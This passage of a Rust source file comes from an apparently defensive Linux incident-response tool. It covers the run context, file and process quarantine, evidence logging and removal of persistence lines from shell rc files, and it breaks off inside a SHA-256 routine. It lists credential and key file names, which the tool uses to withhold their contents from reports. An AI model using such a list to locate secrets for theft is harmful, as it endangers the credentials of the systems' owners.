//! Per-run state.
//!
//! One [`DefenderContext`] is built in `main` and handed to every check. It
//! carries the report file each check appends to, when the run began, and
//! whether the operator asked for verbose output.
//!
//! When `finding_tx` is set the context is running inside the TUI: calls to
//! [`emit`](DefenderContext::emit) send structured [`Finding`]s to the UI
//! thread rather than printing to stdout.

use std::fs::{File, OpenOptions};
use std::io::Write;
use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt, PermissionsExt};
use std::path::{Path, PathBuf};
use std::sync::mpsc::Sender;
use std::time::{Duration, SystemTime};

use super::Result;
use super::finding::{Finding, Severity};

/// Root-only directory for reports, evidence and score logs written by the TUI.
///
/// These used to live at fixed names in `/tmp`, world-readable, where any
/// local user could read the evidence or pre-create the file to make every
/// write fail.
pub const LOG_DIR: &str = "/var/log/linux-defender";

/// Path for a log file called `name` inside [`LOG_DIR`], creating the
/// directory `0700` if needed.
pub fn log_path(name: &str) -> PathBuf {
    let dir = Path::new(LOG_DIR);
    let _ = std::fs::DirBuilder::new()
        .recursive(true)
        .mode(0o700)
        .create(dir);
    let _ = std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700));
    dir.join(name)
}

/// Open `path` for appending, creating it `0600` and refusing to follow a
/// symlink at the final component.
pub fn open_private_append(path: &Path) -> std::io::Result<File> {
    OpenOptions::new()
        .create(true)
        .append(true)
        .mode(0o600)
        .custom_flags(libc::O_NOFOLLOW)
        .open(path)
}

/// Default root for quarantined files. Override with
/// `LINUX_DEFENDER_QUARANTINE_DIR`.
pub const QUARANTINE_DIR: &str = "/var/lib/linux-defender/quarantine";

/// Quarantine root currently in effect.
pub fn quarantine_root() -> PathBuf {
    std::env::var_os("LINUX_DEFENDER_QUARANTINE_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from(QUARANTINE_DIR))
}

/// Where `path` goes in the quarantine: `<root>/<timestamp>/<path>`, keeping
/// the original absolute path so it is obvious where to put it back.
fn quarantine_dest(path: &Path) -> std::io::Result<PathBuf> {
    quarantine_dest_in(&new_quarantine_batch()?, path)
}

/// Create the quarantine root (0700) and return a fresh timestamped batch
/// directory path inside it.
fn new_quarantine_batch() -> std::io::Result<PathBuf> {
    let root = quarantine_root();
    std::fs::DirBuilder::new()
        .recursive(true)
        .mode(0o700)
        .create(&root)?;
    std::fs::set_permissions(&root, std::fs::Permissions::from_mode(0o700))?;
    let stamp = chrono::Local::now().format("%Y%m%dT%H%M%S%.6f").to_string();
    Ok(root.join(stamp))
}

/// Destination for `path` inside an existing quarantine `batch`.
fn quarantine_dest_in(batch: &Path, path: &Path) -> std::io::Result<PathBuf> {
    let rel = path.strip_prefix("/").unwrap_or(path);
    let dest = batch.join(rel);
    if let Some(parent) = dest.parent() {
        std::fs::create_dir_all(parent)?;
    }
    Ok(dest)
}

/// Copy `src` to `dest` with `cp -a`, preserving owner, mode, timestamps and
/// symlinks.
fn cp_preserving(src: &Path, dest: &Path) -> std::io::Result<()> {
    let out = std::process::Command::new("cp")
        .arg("-a")
        .arg("--")
        .arg(src)
        .arg(dest)
        .output()?;
    if out.status.success() {
        Ok(())
    } else {
        Err(std::io::Error::other(
            String::from_utf8_lossy(&out.stderr).trim().to_string(),
        ))
    }
}

/// Move `path` (file, directory or symlink) into the quarantine and return
/// its new location. Falls back to copy-then-remove across filesystems.
pub fn quarantine(path: &Path) -> std::io::Result<PathBuf> {
    let dest = quarantine_dest(path)?;
    move_into_quarantine(path, dest)
}

/// Move every entry inside `dir` into one quarantine batch, keeping `dir`
/// itself. Returns the batch's copy of `dir` and any entries that failed.
pub fn quarantine_dir_contents(
    dir: &Path,
) -> std::io::Result<(PathBuf, Vec<(PathBuf, std::io::Error)>)> {
    let batch = new_quarantine_batch()?;
    let mut failed = Vec::new();
    for entry in std::fs::read_dir(dir)? {
        let path = entry?.path();
        let moved = quarantine_dest_in(&batch, &path).and_then(|d| move_into_quarantine(&path, d));
        if let Err(e) = moved {
            failed.push((path, e));
        }
    }
    Ok((quarantine_dest_in(&batch, dir)?, failed))
}

/// Rename `path` to `dest`, falling back to copy-then-remove across
/// filesystems.
fn move_into_quarantine(path: &Path, dest: PathBuf) -> std::io::Result<PathBuf> {
    // symlink_metadata: a dangling symlink still needs moving.
    std::fs::symlink_metadata(path)?;
    match std::fs::rename(path, &dest) {
        Ok(()) => Ok(dest),
        Err(e) if e.raw_os_error() == Some(libc::EXDEV) => {
            cp_preserving(path, &dest)?;
            let meta = std::fs::symlink_metadata(path)?;
            if meta.is_dir() {
                std::fs::remove_dir_all(path)?;
            } else {
                std::fs::remove_file(path)?;
            }
            Ok(dest)
        }
        Err(e) => Err(e),
    }
}

/// Copy `path` into the quarantine, leaving the original in place. Used
/// before a file is edited in place.
///
/// An edit changes the file a symlink points at (RHEL's `/etc/rc.local` ->
/// `rc.d/rc.local`, a dotfile linked into a dotfiles repo), so that file's
/// content is what is saved: `cp -a` of the link alone would keep nothing.
/// For a symlink, `<copy>.symlink-target` records where it pointed.
pub fn quarantine_copy(path: &Path) -> std::io::Result<PathBuf> {
    let dest = quarantine_dest(path)?;
    let real = std::fs::canonicalize(path)?;
    cp_preserving(&real, &dest)?;
    if std::fs::symlink_metadata(path).is_ok_and(|m| m.file_type().is_symlink()) {
        let name = dest
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        std::fs::write(
            dest.with_file_name(format!("{name}.symlink-target")),
            format!("{} -> {}\n", path.display(), real.display()),
        )?;
    }
    Ok(dest)
}

/// What [`quarantine_process`] copies out of `/proc/<pid>/`.
const PROCESS_EVIDENCE: &[&str] = &["exe", "maps", "cmdline", "environ", "status"];

/// Copy a live process's executable and state into a new quarantine batch
/// (`<root>/<timestamp>/proc/<pid>/{exe,maps,cmdline,environ,status}`, each
/// 0600) and return that directory. For a memfd or deleted binary,
/// `/proc/<pid>/exe` is the only copy of the sample left, and a kill destroys
/// it. Files that cannot be read are skipped; `Err` only when nothing could
/// be saved.
pub fn quarantine_process(pid: u32) -> std::io::Result<PathBuf> {
    let src = PathBuf::from(format!("/proc/{pid}"));
    let dir = quarantine_dest_in(&new_quarantine_batch()?, &src)?;
    std::fs::DirBuilder::new().mode(0o700).create(&dir)?;
    let mut saved = 0;
    let mut last_err = None;
    for name in PROCESS_EVIDENCE {
        // Read then write: procfs files report a size of 0, which trips
        // copy fast paths.
        let copied = std::fs::read(src.join(name)).and_then(|bytes| {
            let mut f = std::fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .mode(0o600)
                .open(dir.join(name))?;
            f.write_all(&bytes)
        });
        match copied {
            Ok(()) => saved += 1,
            Err(e) => last_err = Some(e),
        }
    }
    match (saved, last_err) {
        (0, Some(e)) => Err(e),
        _ => Ok(dir),
    }
}

/// Files whose contents must never be written into a report.
fn is_secret_file(path: &Path) -> bool {
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default();
    let stem = name.trim_end_matches('-');
    matches!(stem, "shadow" | "gshadow" | "krb5.keytab" | "master.passwd")
        || name.ends_with(".keytab")
        || name.ends_with(".key")
        || (name.starts_with("ssh_host_") && name.ends_with("_key"))
        || matches!(
            name.as_str(),
            "id_rsa" | "id_ecdsa" | "id_ed25519" | "id_dsa" | "splunk.secret"
        )
}

/// Replace the password hash field of an `/etc/shadow` line with a marker
/// that says whether a usable hash was set, without revealing it.
pub fn redact_shadow_line(line: &str) -> String {
    let mut fields: Vec<&str> = line.split(':').collect();
    if fields.len() < 2 {
        return line.to_string();
    }
    fields[1] = match fields[1] {
        "" => "<empty>",
        h if h.starts_with('!') || h.starts_with('*') => "<locked>",
        _ => "<hash redacted>",
    };
    fields.join(":")
}

/// Remove every line of `original` equal to `needle` (both trimmed). When a
/// removed line is a shell function header, the function's body goes with
/// it: a `{ ... }` or `( ... )` body opened on the header line, or one that
/// starts on the next non-blank, non-comment line (`sudo()` then `{`).
/// Leaving that body behind would turn it into a brace group or subshell
/// that runs at every shell start. When the body's end cannot be found
/// reliably, nothing is removed. Returns the new text and how many lines
/// were removed, or why nothing could be removed.
pub fn remove_matching_lines(
    original: &str,
    needle: &str,
) -> std::result::Result<(String, usize), &'static str> {
    let needle = needle.trim();
    if needle.is_empty() {
        return Err("empty pattern");
    }
    let lines: Vec<&str> = original.lines().collect();
    let mut keep = vec![true; lines.len()];
    let mut removed = 0usize;
    let mut i = 0;
    while i < lines.len() {
        if lines[i].trim() != needle {
            i += 1;
            continue;
        }
        let end = block_end(&lines, i)?;
        for k in &mut keep[i..=end] {
            *k = false;
        }
        removed += end - i + 1;
        i = end + 1;
    }
    if removed == 0 {
        return Err("line not found");
    }
    let out: String = lines
        .iter()
        .zip(&keep)
        .filter(|(_, k)| **k)
        .map(|(l, _)| format!("{l}\n"))
        .collect();
    Ok((out, removed))
}

/// Index of the last line removed together with `lines[start]`: the end of
/// the function body that line opens or introduces, or `start` itself.
fn block_end(lines: &[&str], start: usize) -> std::result::Result<usize, &'static str> {
    let header = lines[start];
    if brace_delta(header) > 0 {
        return matching_close(lines, start, brace_delta);
    }
    if paren_delta(header) > 0 {
        return paren_body_end(lines, start);
    }
    if !is_bare_function_header(header) {
        return Ok(start);
    }
    // `name()` or `function name` with the body on a later line.
    let Some(body) = (start + 1..lines.len()).find(|&j| {
        let t = lines[j].trim();
        !t.is_empty() && !t.starts_with('#')
    }) else {
        return Err("function header with no body");
    };
    let opener = lines[body].trim_start();
    if opener.starts_with('{') {
        matching_close(lines, body, brace_delta)
    } else if opener.starts_with('(') {
        paren_body_end(lines, body)
    } else {
        Err("function header not followed by a body")
    }
}

/// The line where the delimiters `delta` counts, opened at `lines[open]`,
/// are closed again.
fn matching_close(
    lines: &[&str],
    open: usize,
    delta: fn(&str) -> i64,
) -> std::result::Result<usize, &'static str> {
    let mut depth = delta(lines[open]);
    let mut end = open;
    while depth > 0 {
        end += 1;
        if end >= lines.len() {
            return Err("matched a block that never closes");
        }
        depth += delta(lines[end]);
    }
    Ok(end)
}

/// End of a `( ... )` function body opened at `lines[open]`. A `case`
/// pattern such as `-s)` closes a paren that was never opened, so counting
/// can end early; a body whose last line does not start with `)` is
/// refused rather than cut in half.
fn paren_body_end(lines: &[&str], open: usize) -> std::result::Result<usize, &'static str> {
    let end = matching_close(lines, open, paren_delta)?;
    if end != open && !lines[end].trim_start().starts_with(')') {
        return Err("could not find the end of the function body");
    }
    Ok(end)
}

/// A shell function header with no body on the line: `name()`, `name ()`,
/// `function name`, `function name()`.
fn is_bare_function_header(line: &str) -> bool {
    let t = line.trim();
    let (rest, keyword) = match t.strip_prefix("function") {
        Some(r) if r.starts_with(char::is_whitespace) => (r.trim_start(), true),
        _ => (t, false),
    };
    let name_end = rest
        .find(|c: char| c.is_whitespace() || c == '(')
        .unwrap_or(rest.len());
    let after: String = rest[name_end..]
        .chars()
        .filter(|c| !c.is_whitespace())
        .collect();
    name_end > 0 && (after == "()" || (keyword && after.is_empty()))
}

/// Opening minus closing braces on a shell line.
///
/// Braces inside single or double quotes do not count, and a `#` only starts
/// a comment at the beginning of a word, so `${#arr[@]}`, `$#` and
/// `echo "}"` leave the count alone.
fn brace_delta(line: &str) -> i64 {
    delimiter_delta(line, '{', '}')
}

/// Opening minus closing parentheses on a shell line, with the same quote
/// and comment rules as [`brace_delta`].
fn paren_delta(line: &str) -> i64 {
    delimiter_delta(line, '(', ')')
}

/// Count of `open` minus `close` outside quotes and comments.
fn delimiter_delta(line: &str, open: char, close: char) -> i64 {
    let mut delta = 0i64;
    let mut prev: Option<char> = None;
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    for c in line.chars() {
        if escaped {
            escaped = false;
            prev = Some(c);
            continue;
        }
        match c {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            '#' if !in_single && !in_double && prev.is_none_or(char::is_whitespace) => break,
            c if c == open && !in_single && !in_double => delta += 1,
            c if c == close && !in_single && !in_double => delta -= 1,
            _ => {}
        }
        prev = Some(c);
    }
    delta
}

/// Replace `path` with `contents` atomically (temp file in the same directory,
/// then rename), keeping the original mode and owner. A crash mid-write never
/// leaves a truncated `.bashrc` or crontab behind.
///
/// The temp file has a random name and is created exclusively, so a file or
/// symlink planted at a predictable name cannot block the edit, and it is
/// removed on every failure. A symlink is resolved first: renaming over it
/// would replace the link with a regular file and leave the file it pointed
/// at, the one everything else reads, unchanged.
pub(crate) fn write_replacing(path: &Path, contents: impl AsRef<[u8]>) -> std::io::Result<()> {
    use std::os::unix::fs::MetadataExt;
    let real = std::fs::canonicalize(path)?;
    let meta = std::fs::metadata(&real)?;
    let dir = real
        .parent()
        .ok_or_else(|| std::io::Error::other("file has no parent directory"))?;
    let mut tmp = tempfile::Builder::new()
        .prefix(".linux-defender.")
        .tempfile_in(dir)?;
    tmp.write_all(contents.as_ref())?;
    tmp.as_file().sync_all()?;
    // chown before chmod: chown clears set-id bits.
    let _ = std::os::unix::fs::fchown(tmp.as_file(), Some(meta.uid()), Some(meta.gid()));
    tmp.as_file()
        .set_permissions(std::fs::Permissions::from_mode(meta.mode() & 0o7777))?;
    tmp.persist(&real).map_err(|e| e.error)?;
    Ok(())
}

/// `Some(true)` if `bash -n` accepts `text`, `Some(false)` if it rejects it,
/// `None` when bash cannot be run.
fn shell_syntax_ok(text: &str) -> Option<bool> {
    use std::io::Write as _;
    let mut child = std::process::Command::new("bash")
        .arg("-n")
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .ok()?;
    child.stdin.take()?.write_all(text.as_bytes()).ok()?;
    child.wait().ok().map(|s| s.success())
}

/// State shared by every check in a single run.
#[derive(Clone)]
pub struct DefenderContext {
    /// File each check appends its result to.
    pub report_file: PathBuf,
    /// When the run began, used for the elapsed-time summary.
    pub start_time: SystemTime,
    /// Whether `--verbose` was passed.
    pub verbose: bool,
    /// When set, emit() sends findings here instead of printing.
    pub finding_tx: Option<Sender<Finding>>,
    /// When set, progress()/log_msg() lines are sent here instead of stdout.
    /// Used by the TUI's restore/hardening background threads to avoid
    /// corrupting ratatui's alternate screen.
    pub progress_tx: Option<Sender<String>>,
    /// When the competition started — artifacts created after this time are
    /// flagged as more suspicious.
    pub competition_start: Option<SystemTime>,
    /// Box type the operator confirmed (the TUI's box selection). When set,
    /// checks use it instead of re-detecting from what is installed.
    pub box_type: Option<super::BoxType>,
}

impl std::fmt::Debug for DefenderContext {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("DefenderContext")
            .field("report_file", &self.report_file)
            .field("verbose", &self.verbose)
            .field("in_tui", &self.finding_tx.is_some())
            .finish()
    }
}

impl DefenderContext {
    /// Build a context, stamping the start time as now.
    pub fn new(report_file: PathBuf, verbose: bool) -> Self {
        Self {
            report_file,
            start_time: SystemTime::now(),
            verbose,
            finding_tx: None,
            progress_tx: None,
            competition_start: None,
            box_type: None,
        }
    }

    /// Pin the box type, overriding detection.
    pub fn with_box_type(mut self, box_type: super::BoxType) -> Self {
        self.box_type = Some(box_type);
        self
    }

    /// The pinned box type, or a fresh detection when none was set.
    pub fn box_type(&self) -> super::BoxType {
        self.box_type.unwrap_or_else(super::detect_box_type)
    }

    /// Attach a progress channel so that `progress()` sends lines to the TUI
    /// output pane instead of writing them to stdout.
    pub fn with_progress(mut self, tx: Sender<String>) -> Self {
        self.progress_tx = Some(tx);
        self
    }

    /// Emit a plain status line.
    ///
    /// In TUI mode (progress channel attached) the line is sent to the output
    /// pane.  In CLI mode it is printed to stdout.
    pub fn progress(&self, msg: &str) {
        if let Some(tx) = &self.progress_tx {
            let _ = tx.send(msg.to_string());
        } else {
            println!("{}", msg);
        }
    }

    /// Returns `true` when stdin/stdout are a real terminal and interactive
    /// prompts (`prompt_yes`, `prompt_string`) are safe to call.
    ///
    /// Returns `false` inside the TUI (progress channel is attached) — callers
    /// must skip prompts and proceed with defaults or supplied values.
    pub fn interactive(&self) -> bool {
        self.progress_tx.is_none() && self.finding_tx.is_none()
    }

    /// Send a structured finding to the TUI, or print it in legacy mode.
    ///
    /// Without a findings channel but with a progress channel (the TUI's
    /// Backups, Restore and Router workers) the finding goes to the progress
    /// pane: printing there would scribble over the alternate screen.
    pub fn emit(&self, finding: Finding) {
        if let Some(tx) = &self.finding_tx {
            let _ = tx.send(finding);
        } else if let Some(tx) = &self.progress_tx {
            let _ = tx.send(format!(
                "[{}] {}",
                finding.severity.label(),
                finding.summary
            ));
        } else {
            println!("[{}] {}", finding.severity.label(), finding.summary);
        }
    }

    /// True when the context is wired to a TUI findings channel.
    pub fn in_tui(&self) -> bool {
        self.finding_tx.is_some()
    }

    /// Emit a plain informational message. In TUI mode this becomes an Info
    /// finding; in legacy mode it prints.
    pub fn log_msg(&self, msg: &str) {
        if self.in_tui() {
            self.emit(Finding::new(Severity::Info, "log", msg, ""));
        } else if let Some(tx) = &self.progress_tx {
            let _ = tx.send(msg.to_string());
        } else {
            println!("{}", msg);
        }
    }

    /// Append a line to the run's report file.
    pub fn log(&self, message: &str) -> Result {
        let mut file = open_private_append(&self.report_file)?;
        writeln!(file, "{}", message)?;
        Ok(())
    }

    /// Print only when running with `--verbose`.
    pub fn debug(&self, message: &str) {
        if !self.verbose {
            return;
        }
        if let Some(tx) = &self.progress_tx {
            let _ = tx.send(format!("[debug] {}", message));
        } else if self.finding_tx.is_none() {
            println!("[debug] {}", message);
        }
    }

    // ── Remediation helpers ───────────────────────────────────────────────────

    /// Read a file and emit its content as an evidence record.
    ///
    /// Text files up to `MAX_EVIDENCE_BYTES` are logged verbatim.  Larger or
    /// binary files get a hex dump of the first 512 bytes plus a SHA-256 hash.
    /// The output goes to both the TUI log pane and the on-disk report file.
    pub fn log_evidence_file(&self, path: &Path) {
        const MAX_EVIDENCE_BYTES: usize = 4096;
        const HEX_DUMP_BYTES: usize = 512;

        let banner = format!("══ EVIDENCE: {} ══", path.display());
        self.log_msg(&banner);
        let _ = self.log(&banner);

        // Never copy credential material into a report. A red team routinely
        // sets chattr +i on /etc/shadow, which sends that file through here.
        if is_secret_file(path) {
            let size = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
            let digest = crate::backups::hash::hash_file(path)
                .unwrap_or_else(|e| format!("unavailable ({e})"));
            for msg in [
                format!("  size: {size} bytes"),
                format!("  sha256: {digest}"),
                "  (contents withheld: file holds credentials or key material)".to_string(),
                "══ END EVIDENCE ══".to_string(),
            ] {
                self.log_msg(&msg);
                let _ = self.log(&msg);
            }
            return;
        }

        // Bounded, non-blocking, regular files only: evidence paths are
        // attacker-controlled and may be FIFOs or huge.
        match crate::core::scan::read_regular_file(path, 1024 * 1024) {
            Err(e) => {
                let msg = format!("  (could not read: {})", e);
                self.log_msg(&msg);
                let _ = self.log(&msg);
            }
            Ok(bytes) => {
                // The read is capped at 1 MiB; report the real size and hash
                // the whole file, or the evidence describes a different file.
                let full_size = std::fs::metadata(path)
                    .map(|m| m.len())
                    .unwrap_or(bytes.len() as u64);
                let size_line = if full_size > bytes.len() as u64 {
                    format!("  size: {} bytes (first {} read)", full_size, bytes.len())
                } else {
                    format!("  size: {} bytes", bytes.len())
                };
                self.log_msg(&size_line);
                let _ = self.log(&size_line);

                let is_text = bytes
                    .iter()
                    .all(|&b| b == b'\n' || b == b'\r' || b == b'\t' || (32..=126).contains(&b));

                if is_text {
                    let content =
                        String::from_utf8_lossy(&bytes[..bytes.len().min(MAX_EVIDENCE_BYTES)]);
                    let truncated = bytes.len() > MAX_EVIDENCE_BYTES;
                    if truncated {
                        self.log_msg(&format!("  (truncated at {} bytes)", MAX_EVIDENCE_BYTES));
                    }
                    for line in content.lines() {
                        let l = format!("  | {}", line);
                        self.log_msg(&l);
                        let _ = self.log(&l);
                    }
                } else {
                    let hash = if full_size > bytes.len() as u64 {
                        crate::backups::hash::hash_file(path)
                            .unwrap_or_else(|_| Self::sha256_hex(&bytes))
                    } else {
                        Self::sha256_hex(&bytes)
                    };
                    let hash_line = format!("  sha256: {}", hash);
                    self.log_msg(&hash_line);
                    let _ = self.log(&hash_line);

                    let hex_slice = &bytes[..bytes.len().min(HEX_DUMP_BYTES)];
                    let hex: String = hex_slice
                        .iter()
                        .enumerate()
                        .map(|(i, b)| {
                            if i > 0 && i % 16 == 0 {
                                format!("\n  {:04x}  {:02x}", i, b)
                            } else if i == 0 {
                                format!("  {:04x}  {:02x}", i, b)
                            } else {
                                format!(" {:02x}", b)
                            }
                        })
                        .collect();
                    for line in hex.lines() {
                        let _ = self.log(line);
                    }
                    self.log_msg("  (binary: hex dump written to report file)");
                }
            }
        }

        let end = "══ END EVIDENCE ══";
        self.log_msg(end);
        let _ = self.log(end);
    }

    /// Remove a file or directory, verify it is gone, and log both operations.
    ///
    /// Returns `true` when the path is confirmed absent after removal.
    /// Failure messages are logged but do not panic — the module can decide how
    /// to handle a failed removal.
    pub fn remove_path_logged(&self, path: &Path) -> bool {
        let action_banner = format!("══ ACTION: quarantine {} ══", path.display());
        self.log_msg(&action_banner);
        let _ = self.log(&action_banner);

        // Strip immutable bit before removal — attack artifacts are routinely
        // locked with chattr +i. The Rust binary execs the real chattr binary,
        // bypassing any shell-function overrides installed by shell_poison.
        let path_str = path.display().to_string();
        let chattr_out = std::process::Command::new("chattr")
            .args(["-i", &path_str])
            .output();
        match &chattr_out {
            Ok(o) if o.status.success() => {
                self.debug(&format!("chattr -i {}: ok", path_str));
            }
            Ok(o) => {
                self.debug(&format!(
                    "chattr -i {}: non-zero ({})",
                    path_str,
                    String::from_utf8_lossy(&o.stderr).trim()
                ));
            }
            Err(e) => {
                self.debug(&format!("chattr -i {}: exec failed — {}", path_str, e));
            }
        }

        // Move, never delete: detection is heuristic, and a false positive
        // has to be one `mv` away from undone.
        match quarantine(path) {
            Ok(dest) => {
                let msg = format!(
                    "  moved to quarantine: {} (restore with: mv '{}' '{}')",
                    dest.display(),
                    dest.display(),
                    path.display()
                );
                self.log_msg(&msg);
                let _ = self.log(&msg);
            }
            Err(e) => {
                let msg = format!("  quarantine: FAILED — {}", e);
                self.log_msg(&msg);
                let _ = self.log(&msg);
                // Still check proof below — file might have been gone already.
            }
        }

        // Proof: stat the path to confirm absence.
        // symlink_metadata: `exists()` follows links, so a dangling symlink
        // that failed to move would read as gone.
        let gone = std::fs::symlink_metadata(path).is_err();
        let proof_banner = "══ PROOF ══";
        self.log_msg(proof_banner);
        let _ = self.log(proof_banner);

        if gone {
            let msg = format!("  CONFIRMED GONE: {} no longer exists", path.display());
            self.log_msg(&msg);
            let _ = self.log(&msg);
        } else {
            let msg = format!(
                "  WARNING: {} still exists after removal attempt",
                path.display()
            );
            self.log_msg(&msg);
            let _ = self.log(&msg);
        }

        let end = "══ END ACTION ══";
        self.log_msg(end);
        let _ = self.log(end);

        gone
    }

    /// Log a single line as evidence (for inline entries like cron jobs or SSH keys).
    pub fn log_evidence_line(&self, source: &str, line: &str) {
        let msg = format!("  EVIDENCE in {}: {}", source, line);
        self.log_msg(&msg);
        let _ = self.log(&msg);
    }

    /// Remove a specific line from a text file, logging before and after.
    ///
    /// Matches lines equal to `line_content` after trimming (not substrings),
    /// taking a whole `{ ... }` block when the line opens one.
    /// Returns `true` if the line was found and the file was rewritten cleanly.
    pub fn remove_line_from_file_logged(&self, path: &Path, line_content: &str) -> bool {
        if line_content.trim().is_empty() {
            // An empty needle would match every line.
            let msg = format!(
                "  refusing to remove an empty line pattern from {}",
                path.display()
            );
            self.log_msg(&msg);
            let _ = self.log(&msg);
            return false;
        }
        let action_msg = format!("══ ACTION: remove line from {} ══", path.display());
        self.log_msg(&action_msg);
        let _ = self.log(&action_msg);
        self.log_msg(&format!("  removing: {}", line_content));
        let _ = self.log(&format!("  removing: {}", line_content));

        // Strip immutable bit before rewriting — same reasoning as remove_path_logged.
        let path_str = path.display().to_string();
        let chattr_out = std::process::Command::new("chattr")
            .args(["-i", &path_str])
            .output();
        match &chattr_out {
            Ok(o) if o.status.success() => {
                self.debug(&format!("chattr -i {}: ok", path_str));
            }
            Ok(o) => {
                self.debug(&format!(
                    "chattr -i {}: non-zero ({})",
                    path_str,
                    String::from_utf8_lossy(&o.stderr).trim()
                ));
            }
            Err(e) => {
                self.debug(&format!("chattr -i {}: exec failed — {}", path_str, e));
            }
        }

        let Ok(original) = std::fs::read_to_string(path) else {
            let msg = format!("  FAILED to read {} for line removal", path.display());
            self.log_msg(&msg);
            let _ = self.log(&msg);
            return false;
        };

        // Keep the untouched file in quarantine so the edit can be undone.
        match quarantine_copy(path) {
            Ok(dest) => {
                let msg = format!("  original saved to {}", dest.display());
                self.log_msg(&msg);
                let _ = self.log(&msg);
            }
            Err(e) => {
                let msg = format!(
                    "  could not save original ({e}) — refusing to edit {}",
                    path.display()
                );
                self.log_msg(&msg);
                let _ = self.log(&msg);
                return false;
            }
        }

        let (new_content, removed_count) = match remove_matching_lines(&original, line_content) {
            Ok(r) => r,
            Err(why) => {
                let msg = format!("  {why} — no change made");
                self.log_msg(&msg);
                let _ = self.log(&msg);
                return false;
            }
        };

        // Never turn a valid shell rc file into a broken one (a function left
        // with an empty body is a syntax error that breaks every login).
        if shell_syntax_ok(&original) == Some(true) && shell_syntax_ok(&new_content) == Some(false)
        {
            let msg = format!(
                "  removing it would leave {} with a shell syntax error — edit by hand",
                path.display()
            );
            self.log_msg(&msg);
            let _ = self.log(&msg);
            return false;
        }

        // A symlinked rc file is itself worth knowing about: say which file
        // was really edited.
        if let Ok(target) = std::fs::read_link(path) {
            let msg = format!(
                "  {} is a symlink to {}; editing that file",
                path.display(),
                target.display()
            );
            self.log_msg(&msg);
            let _ = self.log(&msg);
        }

        match write_replacing(path, &new_content) {
            Ok(()) => {
                let msg = format!("  removed {} line(s)", removed_count);
                self.log_msg(&msg);
                let _ = self.log(&msg);

                // Proof: verify line is absent
                let needle = line_content.trim();
                let proof = std::fs::read_to_string(path)
                    .map(|s| !s.lines().any(|l| l.trim() == needle))
                    .unwrap_or(false);
                let proof_msg = format!("══ PROOF: line absent={} in {} ══", proof, path.display());
                self.log_msg(&proof_msg);
                let _ = self.log(&proof_msg);
                proof
            }
            Err(e) => {
                let msg = format!("  FAILED to write {} — {}", path.display(), e);
                self.log_msg(&msg);
                let _ = self.log(&msg);
                false
            }
        }
    }

    /// Run a command for remediation and log its output.
    /// Returns true if the command exited 0.
    pub fn run_remediation(&self, args: &[&str]) -> bool {
        if args.is_empty() {
            return false;
        }

        let action_msg = format!("══ ACTION: {} ══", args.join(" "));
        self.log_msg(&action_msg);
        let _ = self.log(&action_msg);

        match std::process::Command::new(args[0])
            .args(&args[1..])
            .output()
        {
            Err(e) => {
                let msg = format!("  FAILED to run: {}", e);
                self.log_msg(&msg);
                let _ = self.log(&msg);
                false
            }
            Ok(out) => {
                let success = out.status.success();
                let code = out.status.code().unwrap_or(-1);
                let status_msg = format!(
                    "  exit: {} ({})",
                    code,
                    if success { "OK" } else { "FAILED" }
                );
                self.log_msg(&status_msg);
                let _ = self.log(&status_msg);

                for line in String::from_utf8_lossy(&out.stdout).lines() {
                    if !line.trim().is_empty() {
                        let l = format!("  stdout: {}", line);
                        self.log_msg(&l);
                        let _ = self.log(&l);
                    }
                }
                for line in String::from_utf8_lossy(&out.stderr).lines() {
                    if !line.trim().is_empty() {
                        let l = format!("  stderr: {}", line);
                        self.log_msg(&l);
                        let _ = self.log(&l);
                    }
                }

                let end = "══ END ACTION ══";
                self.log_msg(end);
                let _ = self.log(end);
                success
            }
        }
    }

    /// Compute a SHA-256 hex string for the given bytes.
    fn sha256_hex(data: &[u8]) -> String {
        // Simple iterative SHA-256 without an external crate.
        // Constants and algorithm from FIPS 180-4.
        const K: [u32; 64] = [
            0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4,
            0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe,
            0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f,
            0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7,
            0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
            0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
            0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116,
            0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
            0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7,
            0xc67178f2,
        ];

        let mut h: [u32; 8] = [
            0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
            0x5be0cd19,
        ];

        // Pad message
        let bit_len = (data.len() as u64).wrapping_mul(8);
        let mut msg = data.to_vec();
        msg.push(0x80);
        while msg.len() % 64 != 56 {
            msg.push(0);
        }
        msg.extend_from_slice(&bit_len.to_be_bytes());

        for chunk in msg.chunks(64) {
            let mut w = [0u32; 64];
            for i in 0..16 {
                w[i] = u32::from_be_bytes([
                    chunk[4 * i],
                    chunk[4 * i + 1],
                    chunk[4 * i + 2],
                    chunk[4 * i + 3],
                ]);
            }
            for i in 16..64 {
